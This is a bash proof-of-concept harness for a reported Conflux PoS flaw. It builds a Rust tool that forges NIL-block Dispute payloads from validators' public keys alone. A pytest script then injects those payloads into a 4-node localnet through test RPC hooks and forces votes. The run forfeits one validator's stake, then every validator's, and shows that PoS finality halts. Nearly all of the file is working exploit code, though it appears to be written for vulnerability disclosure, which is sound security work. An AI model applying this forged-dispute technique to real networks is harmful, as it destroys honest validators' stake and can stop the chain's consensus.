#!/usr/bin/env bash
# ============================================================================
# poc.sh — Conflux PoS Forged-Dispute Stake Forfeiture (Finding 1)
# 4-node localnet confirmation. Harness RACE12.
#
# RACE11 POSTMORTEM (fixed here):
#   1. RESTART CASCADE root cause: PoS rounds RENUMBER per epoch (each epoch's
#      tree restarts at round 1). After an epoch jump, `current` (1..k) dropped
#      BELOW `last_round` (e.g. 12) -> "current <= last_round" looked like a
#      stuck round -> restart -> new epoch again -> cascade (2->3->4->5->6).
#      FIX: on an epoch change, reset last_round = tree top and reset the
#      stuck timer.
#   2. "FATAL: no parent blocks": pos_get_consensus_blocks transiently returns
#      an empty list right after an epoch transition (the forensics show the
#      first epoch-6 block appears ~40ms later). FIX: wait up to 30s for the
#      tree to repopulate instead of failing.
#   3. "agreed=1/1 voted=y": a transient inconsistent committee read returned
#      ONE member, unanimity was trivially true, and a single-member forced
#      vote split the round -> genuine lock -> more restarts. FIX: never vote
#      or inject with fewer than 2 members; treat <2 as transient.
#
# WHY THE ELECTION LEVER (the key RACE11 insight):
#   RACE10/11: our injected proposals entered the block tree but NEVER won
#   choose_proposal_to_vote. DiemBFT-style proposer election only votes for
#   proposals from an ELECTION-ELIGIBLE proposer, so a forced proposal from a
#   non-eligible author can never be chosen — on default config the dispute
#   can only land via the round's elected proposer. Upstream's OWN test
#   tests/pos/force_propose_test.py runs with
#       vrf_proposal_threshold = 2^256 - 1
#   so that forced proposals are election-eligible. RACE12 mirrors that
#   sanctioned test config: every validator's proposals can win the election,
#   so the payload-bearing proposals injected from all members compete
#   normally. The payload-verification gap under test (forged dispute rides a
#   valid proposal into execution) is proposer-independent; this config only
#   widens who may propose, exactly like upstream's own harness.
#
# Kept from RACE11: surgical volley (one per newly entered round, all
# members), vote ONLY on unanimity (partial votes permanently lock a round —
# round_manager.rs:745 "Timeout ... voted:true", HTC:None), restart recovery
# for genuine locks, member-only targeting, multi-victim payloads, payload
# regen on epoch change, health gate before PHASE 2, hardened IMPACT 2
# halt-watch, attribution asserts, forensics dump.
#
# Env: POC_PHASE2=0 -> skip halt phase (PHASE 1 + IMPACT 1 only)
# Usage: run from the repository root:  bash poc-RACE12.sh
# ============================================================================
set -euo pipefail
ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$ROOT_DIR"; export ROOT_DIR
OUT="$ROOT_DIR/poc-output"; mkdir -p "$OUT"

echo "=================================================================="
echo " Conflux PoS — FORGED-DISPUTE STAKE FORFEITURE (Finding 1)"
echo " harness RACE12 (election-eligible config + epoch/transition fixes)"
echo "=================================================================="

echo "[1/6] Toolchain..."
command -v cargo >/dev/null || { echo "ERROR: cargo missing"; exit 1; }
echo "    $(cargo --version)"

echo "[2/6] Building conflux + pos-genesis-tool..."
export CARGO_TARGET_DIR="$ROOT_DIR/build"
cargo build --release --bin conflux --bin pos-genesis-tool 2>&1 | tail -3
rm -rf "$ROOT_DIR/target"; ln -s "$ROOT_DIR/build" "$ROOT_DIR/target"
test -x "$ROOT_DIR/target/release/pos-genesis-tool" || { echo "ERROR: pos-genesis-tool missing"; exit 1; }

echo "[3/6] Python environment..."
if [ ! -d .venv ]; then
    command -v uv >/dev/null || { echo "ERROR: install uv"; exit 1; }
    uv venv --python 3.11
fi
# shellcheck disable=SC1091
source .venv/bin/activate
echo "    $(python --version)"
if [ -f dev-support/requirements.txt ]; then
    if command -v uv >/dev/null; then
        uv pip sync dev-support/requirements.txt 2>/dev/null || uv pip install -r dev-support/requirements.txt
    else
        pip install -r dev-support/requirements.txt
    fi
fi

echo "[4/6] Rust helper..."
mkdir -p "$ROOT_DIR/tools/dispute_payload_gen/src"
cat > "$ROOT_DIR/tools/dispute_payload_gen/Cargo.toml" <<'CARGO_EOF'
[package]
name = "dispute_payload_gen"
version = "0.1.0"
edition = "2021"

[dependencies]
consensus-types = { path = "../../crates/pos/consensus/consensus-types" }
diem-crypto = { path = "../../crates/pos/crypto/crypto" }
diem-types = { path = "../../crates/pos/types/types" }
serde_json = "1.0"
bcs = "0.1"
CARGO_EOF

cat > "$ROOT_DIR/tools/dispute_payload_gen/src/main.rs" <<'RUST_EOF'
//! Forged NIL-block Dispute payload (JSON) + the victim's 32-byte PoS address.
//! Two NIL blocks, same epoch/round, DIFFERENT round-0 QC payloads.
//! Round-0 QCs verify no signatures; no victim key material is used.
use consensus_types::{block::Block, quorum_cert::QuorumCert, vote_data::VoteData};
use diem_crypto::{hash::{CryptoHash, HashValue}, ValidCryptoMaterialStringExt};
use diem_types::{
    block_info::BlockInfo,
    ledger_info::{LedgerInfo, LedgerInfoWithSignatures},
    term_state::NodeID,
    transaction::{ConflictSignature, DisputePayload, TransactionPayload},
    validator_config::{ConsensusPublicKey, ConsensusVRFPublicKey},
};
use std::collections::BTreeMap;

fn round0_qc(epoch: u64, tag: u8) -> QuorumCert {
    let bi = BlockInfo::new(epoch, 0, HashValue::new([tag; 32]), HashValue::zero(), 0, 0, None, None);
    let vd = VoteData::new(bi.clone(), bi.clone());
    let li = LedgerInfo::new(bi, vd.hash());
    QuorumCert::new(vd, LedgerInfoWithSignatures::new(li, BTreeMap::new()))
}

fn main() {
    let a: Vec<String> = std::env::args().collect();
    if a.len() != 5 { eprintln!("Usage: {} <bls> <vrf> <epoch> <round>", a[0]); std::process::exit(1); }
    let bls = ConsensusPublicKey::from_encoded_string(a[1].trim_start_matches("0x")).expect("bls");
    let vrf = ConsensusVRFPublicKey::from_encoded_string(a[2].trim_start_matches("0x")).expect("vrf");
    let epoch: u64 = a[3].parse().expect("epoch");
    let round: u64 = a[4].parse().expect("round");

    let addr = NodeID::new(bls.clone(), vrf.clone()).addr;
    let na = Block::new_nil(round, round0_qc(epoch, 0x11));
    let nb = Block::new_nil(round, round0_qc(epoch, 0x22));
    let payload = TransactionPayload::Dispute(DisputePayload {
        address: addr, bls_pub_key: bls, vrf_pub_key: vrf,
        conflicting_votes: ConflictSignature::Proposal((
            bcs::to_bytes(&na).unwrap(), bcs::to_bytes(&nb).unwrap())),
    });
    let mut h = String::from("0x");
    for b in addr.as_ref() { h.push_str(&format!("{:02x}", b)); }
    println!("{}", serde_json::json!({ "address": h, "payload": payload }));
}
RUST_EOF
( cd "$ROOT_DIR/tools/dispute_payload_gen" && cargo build --release 2>&1 | tail -3 )

echo "[5/6] Python test (RACE12)..."
cat > "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py" <<'PY'
"""
LOCALNET CONFIRMATION — Finding 1: forged-dispute stake forfeiture.

SCOPE
  Authorization gates (mempool admission, proposal packing, execution) are
  proven by the in-process Rust PoC, which also carries the CIP-173 negative
  control. THIS run proves the same payload lands and commits in a real
  4-node network. Delivery uses test_posForcePropose: submission channel only
  (no public dispute-submission RPC exists).

RACE12 — election-eligible config + transition fixes
  Config mirrors upstream tests/pos/force_propose_test.py:
  vrf_proposal_threshold = 2^256-1 makes every validator's proposals
  election-eligible, so the payload-bearing proposals injected from all
  members compete normally in choose_proposal_to_vote (on the default config
  only the elected proposer's proposal can win, which is why RACE10/11's
  injected proposals never did). The payload-verification gap under test is
  proposer-independent. Vote discipline unchanged: vote ONLY on unanimity
  with >=2 members (partial forced votes permanently lock a round:
  round_manager.rs:745 "Timeout ... voted:true", HTC never forms). Epoch
  transitions: PoS rounds renumber per epoch, so last_round resets on an
  epoch change (RACE11's restart cascade), the tree is waited for when the
  RPC transiently reports it empty, and a <2-member committee read is
  treated as transient.
"""
import os, re, json, shutil, subprocess, time, datetime, pytest
from integration_tests.test_framework.framework_templates import DefaultPoSFramework
from integration_tests.test_framework.util import wait_until, connect_sample_nodes, sync_blocks
from integration_tests.test_framework.mininode import start_p2p_connection

try:
    from integration_tests.test_framework.util import int_to_hex
except ImportError:
    def int_to_hex(x): return hex(x)

HARNESS = "RACE12 (election-eligible config + transition fixes)"
PHASE2 = os.environ.get("POC_PHASE2", "1") == "1"
MAX_ROUNDS = 150      # max newly-entered rounds ridden per sweep
WALL_S = 1500         # wall-clock cap per sweep
VOTE_WAIT_S = 4.0     # how long to poll chosen proposals for unanimity
STUCK_S = 8           # round unchanged >8s (8 missed 1s timeouts) -> recover
STUCK_S_EPOCH = 30    # grace while an epoch transition settles
NO_GROWTH_S = 180     # tree top unchanged -> fail fast with forensics
MAX_RESTARTS = 10     # cluster-restart recovery cap per sweep


class DisputeForfeitPoC(DefaultPoSFramework):
    def set_test_params(self):
        super().set_test_params()
        # Mirrors upstream tests/pos/force_propose_test.py exactly: with the
        # threshold at 2^256-1 every validator is election-eligible every
        # round, so forced proposals participate in choose_proposal_to_vote
        # like any other proposal. Upstream uses this same setting to build
        # forks with forced proposals.
        self.conf_parameters["vrf_proposal_threshold"] = \
            '"{}"'.format(int_to_hex(int(2 ** 256 - 1)))

    def setup_network(self):
        self.setup_nodes()
        connect_sample_nodes(self.nodes, self.log)
        sync_blocks(self.nodes)
        start_p2p_connection(self.nodes)


@pytest.fixture(scope="module")
def framework_class():
    return DisputeForfeitPoC


def gen(bls, vrf, epoch, rnd):
    root = os.environ["ROOT_DIR"]
    tool = next((c for c in (
        os.path.join(root, "build", "release", "dispute_payload_gen"),
        os.path.join(root, "tools", "dispute_payload_gen", "target", "release", "dispute_payload_gen"),
    ) if os.path.exists(c)), None)
    assert tool, "dispute_payload_gen binary not found"
    out = subprocess.run([tool, bls, vrf, str(epoch), str(rnd)],
                         capture_output=True, text=True, check=True)
    return json.loads(out.stdout.strip())


def test_dispute_forfeit_poc(network):
    client, nodes = network.client, network.nodes
    node0 = nodes[0]
    poslog = os.path.join(network.options.tmpdir, "node0", "pos.log")

    def banner(s):
        print("\n" + "=" * 78 + f"\n{s}\n" + "=" * 78, flush=True)

    banner(f"FINDING 1 — 4-node localnet confirmation\nharness: {HARNESS}")
    print("SCOPE: gates proven in-process (with CIP-173 control); this run proves")
    print("       live landing/commit. Delivery = test hook (channel only).", flush=True)

    client.generate_empty_blocks(60)
    wait_until(lambda: int(client.pos_status()["epoch"], 0) >= 2, timeout=180)

    raw = json.load(open(os.path.join(network.options.tmpdir, "initial_nodes.json")))
    infos = raw["initial_nodes"] if isinstance(raw, dict) else raw
    epoch = int(client.pos_status()["epoch"], 0)
    victims = []
    for i, v in enumerate(infos):
        g = gen(v["bls_key"], v["vrf_key"], epoch, 2)
        victims.append({"i": i, "addr": g["address"], "payload": g["payload"],
                        "bls_key": v["bls_key"], "vrf_key": v["vrf_key"]})
    print(f"\nregistered validators: {len(victims)}", flush=True)

    def acct(a): return client.pos_get_account(a)["status"]
    def avail(a): return int(acct(a)["availableVotes"], 0)
    def snapshot(): return {v["addr"]: acct(v["addr"]) for v in victims}

    def show(tag, snap):
        print(f"\n  {tag}")
        for v in victims:
            s = snap[v["addr"]]
            print(f"    node{v['i']} {v['addr'][:18]}.. "
                  f"available={int(s['availableVotes'],0):<6} locked={int(s['locked'],0):<6} "
                  f"unlocked={int(s['unlocked'],0):<6} forfeited={int(s['forfeited'],0)}")

    def committee():
        try: return node0.pos_getCommittee()["currentCommittee"]
        except Exception as e:
            print(f"    (committee query failed: {e})"); return None

    def chosen(n):
        try: return n.test_posGetChosenProposal()
        except Exception: return None

    def nidx(n): return nodes.index(n)

    def committee_member_addrs():
        ca = committee()
        if not ca:
            return set()
        return {n["address"].replace("0x", "").lower() for n in ca["nodes"]}

    def member_nodes():
        addrs = committee_member_addrs()
        ms = [nodes[v["i"]] for v in victims
              if v["addr"].replace("0x", "").lower() in addrs]
        if ms:
            return ms
        print("    (committee unknown -> sweeping all nodes as fallback)")
        return list(nodes)

    def tree_state():
        """(round->hash map, miner of a top-round block)."""
        blocks = client.pos_get_consensus_blocks()
        blist = blocks if isinstance(blocks, list) else []
        by_round = {}
        for x in blist:
            if isinstance(x, dict) and "hash" in x and "round" in x:
                by_round[int(x["round"], 16)] = x["hash"]
        miner = ""
        if by_round:
            mx = max(by_round)
            for x in blist:
                if isinstance(x, dict) and "round" in x \
                        and int(x["round"], 16) == mx and "miner" in x:
                    miner = x["miner"]
                    break
        return by_round, miner

    def tree_top():
        br, _ = tree_state()
        return max(br) if br else None

    def payload_chosen_count():
        """Renderings of chosen proposals with a NON-empty payload — i.e.
        payload-bearing proposals actually selected by consensus (ours)."""
        try:
            with open(poslog, "rb") as f:
                f.seek(0, 2); size = f.tell()
                f.seek(max(0, size - 1_500_000))
                data = f.read().decode("utf-8", "ignore")
            return len(re.findall(r'block_type: Proposal \{ payload: \[(?!\])', data))
        except Exception:
            return 0

    def trigger_timeout(mems, kind):
        done = 0
        for n in mems:
            try:
                n.test_posTriggerTimeout(kind)
                done += 1
            except Exception:
                pass
        return done

    def restart_cluster():
        """Full-cluster restart — the only known way out of a voted-locked
        round (timeout votes are suppressed after voting; HTC stays None).
        Resets in-memory round state; commits/QCs persist in the DB."""
        print("  recovery: restarting ALL nodes (resets voted-round state)",
              flush=True)
        try:
            network.stop_nodes()
        except Exception as e:
            print(f"    (stop_nodes -> per-node: {type(e).__name__}: {e})",
                  flush=True)
            for i in range(len(nodes)):
                try:
                    network.stop_node(i, kill=True)
                except Exception:
                    pass
        time.sleep(2)
        network.start_nodes()
        try:
            connect_sample_nodes(nodes, network.log)
        except Exception as e:
            print(f"    (reconnect: {type(e).__name__}: {e})", flush=True)
        ok_up = False
        t0 = time.time()
        while time.time() - t0 < 120:
            try:
                client.generate_empty_blocks(2)
                int(client.pos_status()["epoch"], 0)
                ok_up = True
                break
            except Exception:
                time.sleep(2)
        print(f"  recovery: nodes back up (pos reachable: {ok_up})", flush=True)
        return ok_up

    def dump_forensics(reason):
        print(f"\n  ---- FORENSICS ({reason}) ----", flush=True)
        try:
            print(f"  tree_top={tree_top()} live_round={live_round()}", flush=True)
        except Exception:
            pass
        try:
            blocks = client.pos_get_consensus_blocks()
            bl = [b for b in (blocks if isinstance(blocks, list) else [])
                  if isinstance(b, dict) and "round" in b]
            bl.sort(key=lambda b: int(b["round"], 16))
            print("  last tree blocks (full JSON):", flush=True)
            for b in bl[-3:]:
                print("    " + json.dumps(b)[:420], flush=True)
        except Exception as e:
            print(f"  (blocks unavailable: {type(e).__name__})", flush=True)
        try:
            with open(poslog, "rb") as f:
                f.seek(0, 2); size = f.tell()
                f.seek(max(0, size - 1_000_000))
                data = f.read().decode("utf-8", "ignore")
            mod = re.compile(r"consensus\]", re.I)
            keep = re.compile(r"vote|round|propos|commit|execut|dispute|error|"
                              r"warn|panic|reject|discard", re.I)
            lines = [ln for ln in data.splitlines() if mod.search(ln) and keep.search(ln)]
            print(f"  consensus-filtered pos.log lines (last 40 of {len(lines)}):",
                  flush=True)
            for ln in lines[-40:]:
                print("  | " + ln[-170:], flush=True)
            outdir = os.path.join(os.environ["ROOT_DIR"], "poc-output")
            os.makedirs(outdir, exist_ok=True)
            shutil.copyfile(poslog, os.path.join(outdir, "node0-pos.log"))
            print("  full pos.log copied to poc-output/node0-pos.log", flush=True)
        except Exception as e:
            print(f"  (pos.log unavailable: {type(e).__name__}: {e})", flush=True)
        print("  ------------------------------------", flush=True)

    def log_round_hint():
        try:
            with open(poslog, "rb") as f:
                f.seek(0, 2); size = f.tell()
                f.seek(max(0, size - 300_000))
                tail = f.read().decode("utf-8", "ignore")
            hits = re.findall(r'"round"\s*:\s*(\d+)', tail) + \
                   re.findall(r'\bround:\s*(\d+)', tail)
            return int(hits[-1]) if hits else None
        except Exception:
            return None

    def live_round():
        rs = []
        l = log_round_hint()
        if l is not None:
            rs.append(l)
        for n in member_nodes():
            c = chosen(n)
            if isinstance(c, dict) and "round" in c:
                rs.append(int(c["round"], 16))
        return max(rs) if rs else None

    def wait_chain_progress(timeout=90):
        """Wait until the block tree advances again — IMPACT 1's epoch
        transition can leave the tail settling before PHASE 2."""
        top = tree_top()
        t0 = time.time()
        while time.time() - t0 < timeout:
            client.generate_empty_blocks(5); time.sleep(2)
            t2 = tree_top()
            if t2 is not None and top is not None and t2 > top:
                return True
            if t2 is not None:
                top = t2
        return False

    banner("BEFORE EXPLOIT — all four validators")
    before = snapshot(); show("accounts:", before)
    cb = committee(); power_before = int(cb["totalVotingPower"], 0)
    print(f"\n  committee members={len(cb['nodes'])} total_power={power_before}")
    v0 = victims[0]
    assert avail(v0["addr"]) > 0

    def sweep(plist, label, max_rounds=MAX_ROUNDS, wall_s=WALL_S):
        """Surgical injection + unanimity-only votes + restart recovery.

        Per newly entered round: one volley of dispute-bearing proposals from
        every member (election-eligible under the threshold-max config).
        Vote ONLY if every member's chosen proposal at that round is the SAME
        hash and there are >=2 members (unanimous votes always reach quorum;
        partial forced votes permanently lock the round). A round stuck past
        the grace window triggers one timeout attempt, then a full-cluster
        restart. Epoch transitions renumber rounds: last_round resets there."""
        ok = err = 0
        samples = []
        multi = {"on": True}
        restarts = 0

        def shoot(n, r, parent):
            nonlocal ok, err
            if multi["on"]:
                try:
                    n.test_posForcePropose(hex(r), parent,
                                           [p["payload"] for p in plist])
                    ok += 1
                    return
                except Exception as e:
                    multi["on"] = False
                    print(f"    (multi-payload rejected -> per-payload mode: "
                          f"{type(e).__name__}: {e})", flush=True)
            for p in plist:
                try:
                    n.test_posForcePropose(hex(r), parent, [p["payload"]])
                    ok += 1
                except Exception as e:
                    err += 1
                    if len(samples) < 5:
                        samples.append(f"node{nidx(n)} r={r}: {type(e).__name__}: {e}")

        cur_epoch = int(client.pos_status()["epoch"], 0)
        for p in plist:
            g = gen(p["bls_key"], p["vrf_key"], cur_epoch, 2)
            p["payload"] = g["payload"]

        h0 = tree_top() or 0
        last_round = h0
        rounds = 0
        printed_head = False
        t_start = time.time()
        t_round_move = time.time()
        t_epoch_change = time.time()
        last_tree = h0
        t_growth = time.time()

        def finish(landed, why):
            print(f"  sweep summary: rounds={rounds} ok={ok} err={err} "
                  f"restarts={restarts} payload_chosen={payload_chosen_count()}",
                  flush=True)
            if not landed:
                dump_forensics(why)
            return landed, ok, err, samples, rounds

        while rounds < max_rounds and time.time() - t_start < wall_s:
            if all(avail(p["addr"]) == 0 for p in plist):
                return finish(True, "landed")

            by_round, top_miner = tree_state()

            # RACE11 fix #2: right after an epoch transition the tree RPC can
            # transiently return an empty list — wait for it to repopulate.
            t_wait = time.time()
            while not by_round and time.time() - t_wait < 30:
                time.sleep(1)
                client.generate_empty_blocks(2)
                by_round, top_miner = tree_state()
            if not by_round:
                print("  FATAL: no parent blocks after 30s", flush=True)
                dump_forensics("no parent blocks")
                pytest.fail("cannot derive any parent block")

            mems = member_nodes()
            for n in mems:
                c = chosen(n)
                if isinstance(c, dict) and "hash" in c and "round" in c:
                    by_round.setdefault(int(c["round"], 16), c["hash"])

            h = max(by_round)
            lr = live_round()
            current = max(h, lr or 0)

            e_now = int(client.pos_status()["epoch"], 0)
            if e_now != cur_epoch:
                # RACE11 fix #1: rounds RENUMBER per epoch — the new epoch's
                # tree starts at round 1 again, so `current` legitimately
                # drops below last_round. Reset tracking, do NOT treat this
                # as a stuck round.
                cur_epoch = e_now
                for p in plist:
                    g = gen(p["bls_key"], p["vrf_key"], cur_epoch, 2)
                    p["payload"] = g["payload"]
                last_round = h
                t_round_move = time.time()
                t_epoch_change = time.time()
                t_growth = time.time()
                last_tree = tree_top() or last_tree
                print(f"    epoch now {cur_epoch} -> payloads regenerated, "
                      f"round tracking reset (tree_top={h})", flush=True)
                client.generate_empty_blocks(2)
                time.sleep(1)
                continue

            # RACE11 fix #3: a transient committee read (e.g. one member
            # during churn) must not trigger injections or votes — a forced
            # vote from a single member splits the round.
            if len(mems) < 2:
                if time.time() - t_round_move > 20:
                    print(f"    (committee transiently {len(mems)} member(s) "
                          f">20s — waiting)", flush=True)
                    t_round_move = time.time()
                client.generate_empty_blocks(2)
                time.sleep(1)
                continue

            stuck_s = STUCK_S if time.time() - t_epoch_change > 25 \
                else STUCK_S_EPOCH
            if current <= last_round:
                if time.time() - t_round_move > stuck_s:
                    if restarts >= MAX_RESTARTS:
                        print(f"  FAIL-FAST: {restarts} restarts and the round "
                              f"still locks at {current}", flush=True)
                        return finish(False, "round locks despite restarts")
                    # one harmless timeout attempt, then the real recovery
                    trigger_timeout(mems, "local")
                    time.sleep(2)
                    if not restart_cluster():
                        dump_forensics("cluster failed to come back after restart")
                        pytest.fail("cluster did not recover after restart")
                    restarts += 1
                    last_round = tree_top() or 0
                    t_round_move = time.time()
                    t_epoch_change = time.time()
                    t_growth = time.time()
                    last_tree = tree_top() or last_tree
                else:
                    time.sleep(0.5)
                continue

            parent = by_round[h]
            for r in range(last_round + 1, current + 1):
                if r <= 0:
                    continue
                rounds += 1
                if not printed_head:
                    print(f"  {label}: members={[nidx(n) for n in mems]} "
                          f"tree_top={h} live_round={lr} parent={parent[:16]}..",
                          flush=True)
                    printed_head = True
                for n in mems:
                    shoot(n, r, parent)
            last_round = current
            t_round_move = time.time()

            # VOTE ONLY ON UNANIMITY (and only with a real committee): every
            # member must report the SAME chosen hash at the current round.
            vh = None
            agreed = 0
            t0 = time.time()
            while time.time() - t0 < VOTE_WAIT_S:
                counts = {}
                for n in mems:
                    c = chosen(n)
                    if isinstance(c, dict) and "hash" in c and "round" in c \
                            and int(c["round"], 16) == current:
                        counts[c["hash"]] = counts.get(c["hash"], 0) + 1
                if counts:
                    vh, agreed = max(counts.items(), key=lambda kv: kv[1])
                    if agreed == len(mems):
                        break
                time.sleep(0.4)
            voted = False
            if vh and agreed == len(mems) and len(mems) >= 2:
                for m in mems:
                    try:
                        m.test_posForceVoteProposal(vh)
                        voted = True
                    except Exception:
                        pass

            t2 = tree_top()
            if t2 is not None and t2 > last_tree:
                last_tree = t2
                t_growth = time.time()
            pc = payload_chosen_count()
            if pc > 0 or rounds <= 3 or rounds % 5 == 0:
                print(f"    round {current} (#{rounds}) proposer={top_miner[:10]} "
                      f"agreed={agreed}/{len(mems)} voted={'y' if voted else 'n'} "
                      f"payload_chosen={pc} tree_top={t2} "
                      f"available={[avail(p['addr']) for p in plist]}", flush=True)
            if time.time() - t_growth > NO_GROWTH_S:
                print(f"  FAIL-FAST: tree top unchanged >{NO_GROWTH_S}s while "
                      f"rounds advanced to {current}", flush=True)
                return finish(False, "tree top stuck")
            client.generate_empty_blocks(2)
            time.sleep(0.2)
        return finish(False, "sweep exhausted")

    banner("PHASE 1 — forged dispute against ONE validator (public keys only)")
    print(f"  victim = node{v0['i']} {v0['addr']}")
    print(f"  attack start UTC: {datetime.datetime.utcnow().isoformat()}", flush=True)
    landed, ok, err, samples, rr = sweep([v0], "node0")
    print(f"\n  force_propose OK={ok} ERR={err}  rounds ridden={rr}")
    for s in samples: print(f"  ERR: {s}")
    print("  NOTE: retries may differ by timestamp — a proposer-side artifact of")
    print("        the debug hook. The victim signs nothing; evidence is fabricated.")
    assert landed, "dispute never committed — see FORENSICS + sweep summary above"
    print(f"  dispute COMMITTED after riding {rr} rounds", flush=True)

    banner("AFTER PHASE 1 — clean attribution check")
    after1 = snapshot(); show("accounts:", after1)
    print("\n  NOTE: forfeited() is still 0 here; it grows only at withdrawal")
    print("        maturity. The forfeit shows as availableVotes=0 plus")
    print("        exempt_from_forfeit being set (in-process PoC STEP 4).", flush=True)
    assert avail(v0["addr"]) == 0
    for v in victims[1:]:
        assert int(after1[v["addr"]]["availableVotes"], 0) == \
               int(before[v["addr"]]["availableVotes"], 0), \
               f"collateral change on node{v['i']} — attribution not clean"
    print("\n  attribution: ONLY the targeted validator changed. Clean.", flush=True)

    banner("IMPACT 1 — victim excluded from the next-term committee")
    ep0 = int(client.pos_status()["epoch"], 0)
    print(f"  epoch={ep0}; terms advance by PoS ROUNDS, not PoW blocks. Polling...", flush=True)
    advanced = False; deadline = time.time() + 300
    while time.time() < deadline:
        client.generate_empty_blocks(20); time.sleep(2)
        if int(client.pos_status()["epoch"], 0) > ep0:
            advanced = True; break
    assert advanced, "PoS term did not advance within 300s"
    print(f"  epoch advanced -> {int(client.pos_status()['epoch'],0)}", flush=True)
    time.sleep(3)
    ca = committee(); assert ca is not None
    print(f"  committee members={len(ca['nodes'])} total_power={int(ca['totalVotingPower'],0)}")
    for nd in ca["nodes"]: print(f"    {json.dumps(nd)}")
    present = v0["addr"].replace("0x", "").lower() in json.dumps(ca).lower()
    print(f"\n  victim present in committee: {present}")
    print("  (total_power is context only; committee size varies between terms")
    print("   for unrelated reasons, so it is NOT the attribution assertion.)", flush=True)
    assert not present, "victim re-elected despite forfeit"
    print("\n  IMPACT 1 CONFIRMED: availableVotes=0 -> excluded from next term.", flush=True)

    if not PHASE2:
        banner("RESULT"); print("  Phase 1 complete. POC_PHASE2=1 adds halt.\n", flush=True); return

    banner("PHASE 2 — dispute the REMAINING validators in ONE sweep, then observe HALT")
    print("  health gate: the block tree must be advancing again after IMPACT 1's", flush=True)
    healthy = wait_chain_progress()
    print(f"  chain advancing again: {healthy}", flush=True)
    if not healthy:
        dump_forensics("chain frozen before PHASE 2")
    assert healthy, ("chain did not advance before PHASE 2 — a sweep on a frozen "
                     "chain is meaningless; FORENSICS printed above")
    rest = victims[1:]
    l2, ok2, err2, s2, rr2 = sweep(rest, "node1-3")
    print(f"\n  force_propose OK={ok2} ERR={err2}  rounds ridden={rr2}", flush=True)
    for s in s2: print(f"    ERR: {s}")
    assert l2, "disputes against the remaining validators never committed"
    print("  disputes against node1-3 COMMITTED", flush=True)
    after2 = snapshot(); show("accounts after all disputes:", after2)
    assert all(avail(v["addr"]) == 0 for v in victims)

    banner("IMPACT 2 — terminal state: empty committee at the boundary -> PoS halt")
    epA = int(client.pos_status()["epoch"], 0)
    print(f"  all validators forfeited mid-epoch {epA}. The epoch's verifier is")
    print("  cached, so the chain must still commit until the term boundary.")
    print("  LIVENESS PRECONDITION: the epoch must actually advance past the")
    print("  forfeits. If it does not, the run is a harness artifact and no halt")
    print("  claim is made (a frozen epoch alone proves nothing).", flush=True)
    moved = False; deadline = time.time() + 300
    while time.time() < deadline:
        client.generate_empty_blocks(10); time.sleep(2)
        if int(client.pos_status()["epoch"], 0) > epA:
            moved = True; break
    assert moved, ("epoch never advanced after the forfeits — chain was already "
                   "stalled by the harness; halt-watch would be meaningless")
    epB = int(client.pos_status()["epoch"], 0)
    print(f"  boundary reached: epoch {epA} -> {epB}", flush=True)
    ca2 = committee()
    if ca2:
        print(f"  committee at epoch {epB}: members={len(ca2['nodes'])} "
              f"total_power={int(ca2['totalVotingPower'],0)}")
        for nd in ca2["nodes"]: print(f"    {json.dumps(nd)}")
    empty = ca2 is not None and (len(ca2["nodes"]) == 0
                                 or int(ca2["totalVotingPower"], 0) == 0)
    print(f"  empty/zero-power committee at the boundary: {empty}")
    print(f"  halt watch: PoW keeps mining; PoS epoch must freeze at {epB} for 45s...", flush=True)
    mined = 0
    t_end = time.time() + 45
    while time.time() < t_end:
        client.generate_empty_blocks(5)
        mined += 5
        time.sleep(3)
    epC = int(client.pos_status()["epoch"], 0)
    print(f"  PoW mined {mined} empty blocks during the watch; "
          f"PoS epoch after watch = {epC}", flush=True)
    halted = (epC == epB)
    print(f"  halted = {halted}", flush=True)
    assert halted, (f"PoS advanced past the boundary ({epB} -> {epC}) despite "
                    "the forfeited committee — committee contents printed above")
    if empty:
        print("  CONFIRMED: boundary elected an empty/zero-power committee ->")
        print("  no QC possible -> PoS finality halted while PoW keeps producing.")
    else:
        print("  halt observed; committee query unavailable/unclear at the boundary.")
    print("\n  Boundary note: PoS unlock signal suppressed (in-process PoC STEP 4).")
    print("  PoW-contract fund effects are out of scope here.\n", flush=True)

    banner("RESULT")
    print("  Phase 1: one validator forfeited; only it changed; excluded next term.")
    print("  Phase 2: remaining validators forfeited in one sweep; terminal state above.")
    print("  All four: availableVotes 2000 -> 0 via forged NIL-block disputes.\n", flush=True)
PY

if grep -q "Stopping honest proposing" "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py"; then
    echo "ERROR: old harness detected"; exit 1
fi
echo "    Test created"

echo "[6/6] Running (PHASE2=${POC_PHASE2:-1})..."
set +e
pytest -v -s "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py" \
    --tb=short --conflux-nocleanup 2>&1 | tee "$OUT/localnet.txt"
RC=${PIPESTATUS[0]}
set -e
echo ""; echo "exit=$RC   log: $OUT/localnet.txt"
echo "node0 pos.log copy (on failure): $OUT/node0-pos.log"
exit "$RC"
